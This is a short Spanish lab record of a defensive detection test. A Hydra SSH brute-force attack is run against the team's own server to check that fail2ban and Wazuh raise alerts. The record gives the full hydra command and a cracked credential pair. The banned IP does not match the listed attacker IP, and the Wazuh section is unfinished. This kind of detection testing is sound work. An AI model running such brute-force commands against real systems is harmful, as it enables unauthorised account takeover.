# Fuerza bruta con Hydra contra SSH

## Objetivo
Comprobar que un ataque de fuerza bruta contra SSH en omnisoc-server se detecta 
y genera alerta en Wazuh.

## Entorno
| Rol | Máquina | IP |
|---|---|---|
| Atacante | omni-kali | 192.168.15.164 |
| Objetivo | omnisoc-server | 192.168.15.122 |

## Ataque
Comando:
```bash
hydra -L users.txt -P pass.txt ssh://192.168.15.122 -t 4 -V
```

Primer intento (11:41:56): 4 contraseñas probadas, acierto en la última.
Resultado: `iker:iker`

## Detección

### fail2ban
- Total failed: 6
- IP baneada: 192.168.15.133
- Log: `/var/log/fail2ban.log` → `Ban 192.168.15.133`

### Wazuh
Pendiente de rellenar con rule_id, nivel y hora de la alerta sacados del dashboard.

## Notas
El ataque fue respondido automáticamente por fail2ban con bloqueo de IP. 
Falta confirmar si la alerta también aparece en el dashboard de Wazuh para 
cerrar el criterio de "hecho" del kanban.

## Relacionado
- RNF2 (tiempo de detección)
- F6 — Registro de incidentes
